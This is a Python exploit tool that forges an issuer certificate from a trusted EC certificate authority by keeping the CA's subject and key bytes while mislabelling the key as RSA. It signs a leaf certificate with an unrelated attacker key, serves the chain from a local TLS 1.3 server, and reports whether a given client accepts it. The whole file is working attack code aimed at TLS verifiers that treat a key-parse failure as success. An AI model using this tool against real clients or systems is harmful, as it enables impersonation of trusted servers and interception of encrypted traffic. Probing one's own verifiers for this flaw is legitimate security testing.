#!/usr/bin/env python3
"""tlschain-forge: build a forged issuer certificate and probe TLS client verifiers.

The forged issuer keeps the trusted CA's subject and extracted public-key bytes,
but declares rsaEncryption and carries a key encoding that cannot be parsed as
RSA. Verifiers that treat a negative "parse failed" result as success accept a
leaf signed by an unrelated attacker key.

Subcommands:
  forge   --ca CA.pem --out DIR [--keep-point-prefix] [--no-ca]
  serve   --port N --chain CHAIN.pem --key KEY.pem
  probe   --chain ... --key ... --ca ... --client-cmd "..." [--ok-regex RE]

`probe` starts the TLS 1.3 server, runs the client command (with {port} and {ca}
substituted), and prints ACCEPTED / REJECTED.
"""
import argparse
import os
import re
import socket
import ssl
import subprocess
import sys
import tempfile
import threading


def read_tlv(buf, off):
    tag = buf[off]
    ln = buf[off + 1]
    hdr = 2
    if ln & 0x80:
        n = ln & 0x7F
        ln = int.from_bytes(buf[off + 2:off + 2 + n], "big")
        hdr = 2 + n
    cstart = off + hdr
    return tag, off, cstart, cstart + ln


def children(buf, cstart, cend):
    out, p = [], cstart
    while p < cend:
        t, o, cs, ce = read_tlv(buf, p)
        out.append((t, o, cs, ce))
        p = ce
    return out


def enc_len(n):
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def enc(tag, content):
    return bytes([tag]) + enc_len(len(content)) + content


def load_ca(path):
    data = open(path, "rb").read()
    if b"-----BEGIN" in data:
        import subprocess as sp
        r = sp.run(["openssl", "x509", "-in", path, "-outform", "DER"],
                   capture_output=True, check=True)
        return r.stdout
    return data


def forge(ca_der, keep_point_prefix=False, no_ca=False):
    ot, oo, ocs, oce = read_tlv(ca_der, 0)
    if ot != 0x30:
        raise SystemExit("CA is not a DER SEQUENCE")
    kids = children(ca_der, ocs, oce)
    if len(kids) != 3:
        raise SystemExit("unexpected certificate layout")
    tbs, sigalg, sigval = kids
    tbs_kids = children(ca_der, tbs[2], tbs[3])
    if len(tbs_kids) < 7:
        raise SystemExit("unexpected TBS layout")
    spki = tbs_kids[6]
    spki_kids = children(ca_der, spki[2], spki[3])
    bs = spki_kids[1]
    if bs[0] != 0x03:
        raise SystemExit("SPKI key is not BIT STRING")
    bs_content = ca_der[bs[2]:bs[3]]
    point = bs_content[1:]
    if point[:1] != b"\x04":
        raise SystemExit("CA public key is not an uncompressed EC point")
    pubkey = point[1:]

    rsa_oid = bytes.fromhex("06092a864886f70d010101")
    new_alg = enc(0x30, rsa_oid + bytes.fromhex("0500"))
    new_point = (b"\x04" if keep_point_prefix else b"") + pubkey
    new_bitstring = enc(0x03, b"\x00" + new_point)
    new_spki = enc(0x30, new_alg + new_bitstring)

    body = b"".join(ca_der[k[1]:k[3]] for k in tbs_kids[:6]) + new_spki
    if not no_ca:
        body += b"".join(ca_der[k[1]:k[3]] for k in tbs_kids[7:])
    new_tbs = enc(0x30, body)
    return enc(0x30, new_tbs + ca_der[sigalg[1]:sigalg[3]] + ca_der[sigval[1]:sigval[3]])


def gen_material(ca_path, outdir, keep_point_prefix=False, no_ca=False, cn="localhost"):
    os.makedirs(outdir, exist_ok=True)
    ca_der = load_ca(ca_path)
    fake = forge(ca_der, keep_point_prefix, no_ca)
    fake_der = os.path.join(outdir, "fake-issuer.der")
    open(fake_der, "wb").write(fake)
    run = lambda *a: subprocess.run(a, check=True, capture_output=True)
    fake_pem = os.path.join(outdir, "fake-issuer.pem")
    run("openssl", "x509", "-inform", "DER", "-in", fake_der, "-out", fake_pem)
    key = os.path.join(outdir, "leaf.key")
    run("openssl", "ecparam", "-name", "prime256v1", "-genkey", "-noout", "-out", key)
    leaf = os.path.join(outdir, "leaf.pem")
    run("openssl", "req", "-x509", "-new", "-key", key, "-sha256", "-days", "3650",
        "-subj", "/CN=" + cn, "-addext", "subjectAltName=DNS:%s,IP:127.0.0.1" % cn,
        "-addext", "basicConstraints=critical,CA:FALSE",
        "-addext", "keyUsage=critical,digitalSignature",
        "-addext", "extendedKeyUsage=serverAuth", "-out", leaf)
    chain = os.path.join(outdir, "chain.pem")
    with open(chain, "wb") as f:
        for p in (leaf, fake_pem):
            f.write(open(p, "rb").read())
    with open(os.path.join(outdir, "leaf-only.pem"), "wb") as f:
        f.write(open(leaf, "rb").read())
    return {"fake": fake_pem, "leaf": leaf, "key": key, "chain": chain,
            "leaf_only": os.path.join(outdir, "leaf-only.pem")}


def serve(port, chain, key, ready: threading.Event):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_3
    ctx.load_cert_chain(certfile=chain, keyfile=key)
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", port))
    srv.listen(1)
    print("SERVER_LISTENING", flush=True)
    ready.set()
    conn, _ = srv.accept()
    try:
        tls = ctx.wrap_socket(conn, server_side=True)
        data = tls.recv(8192)
        print("SERVER_RECEIVED %r" % data, flush=True)
        tls.sendall(b"HTTP/1.0 200 OK\r\nContent-Length: 5\r\n\r\nhello")
        tls.close()
    except Exception as e:  # handshake rejected by the probe side
        print("SERVER_TLS_ERROR %s" % e, flush=True)


def probe(args):
    m = gen_material(args.ca, args.out, args.keep_point_prefix, args.no_ca, args.host)
    ready = threading.Event()
    t = threading.Thread(target=serve, args=(args.port, m["chain"], m["key"], ready), daemon=True)
    t.start()
    ready.wait(5)
    cmd = args.client_cmd.format(port=args.port, ca=args.ca)
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=args.timeout)
        out = (r.stdout or "") + (r.stderr or "")
        rc = r.returncode
    except subprocess.TimeoutExpired as e:
        out = (e.stdout or "") + (e.stderr or "")
        rc = 124
    print("CLIENT_CMD:", cmd)
    print("CLIENT_RC:", rc)
    for line in out.splitlines()[-8:]:
        print("CLIENT:", line)
    ok = re.search(args.ok_regex, out) is not None
    print("VERDICT:", "ACCEPTED" if ok else "REJECTED")
    return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)
    f = sub.add_parser("forge")
    f.add_argument("--ca", required=True)
    f.add_argument("--out", required=True)
    f.add_argument("--keep-point-prefix", action="store_true")
    f.add_argument("--no-ca", action="store_true")
    f.add_argument("--cn", default="localhost")

    s = sub.add_parser("serve")
    s.add_argument("--port", type=int, required=True)
    s.add_argument("--chain", required=True)
    s.add_argument("--key", required=True)

    p = sub.add_parser("probe")
    p.add_argument("--ca", required=True)
    p.add_argument("--client-cmd", required=True)
    p.add_argument("--ok-regex", default="HANDSHAKE_COMPLETE|Verification: OK")
    p.add_argument("--port", type=int, default=18443)
    p.add_argument("--host", default="localhost")
    p.add_argument("--out", default=None)
    p.add_argument("--timeout", type=float, default=15.0)
    p.add_argument("--keep-point-prefix", action="store_true")
    p.add_argument("--no-ca", action="store_true")

    args = ap.parse_args()
    if args.cmd == "forge":
        m = gen_material(args.ca, args.out, args.keep_point_prefix, args.no_ca, args.cn)
        print("chain:", m["chain"])
        print("leaf:", m["leaf"])
        print("key:", m["key"])
    elif args.cmd == "serve":
        serve(args.port, args.chain, args.key, threading.Event())
    else:
        if args.out is None:
            args.out = tempfile.mkdtemp(prefix="chainforge-")
        sys.exit(probe(args))


if __name__ == "__main__":
    main()
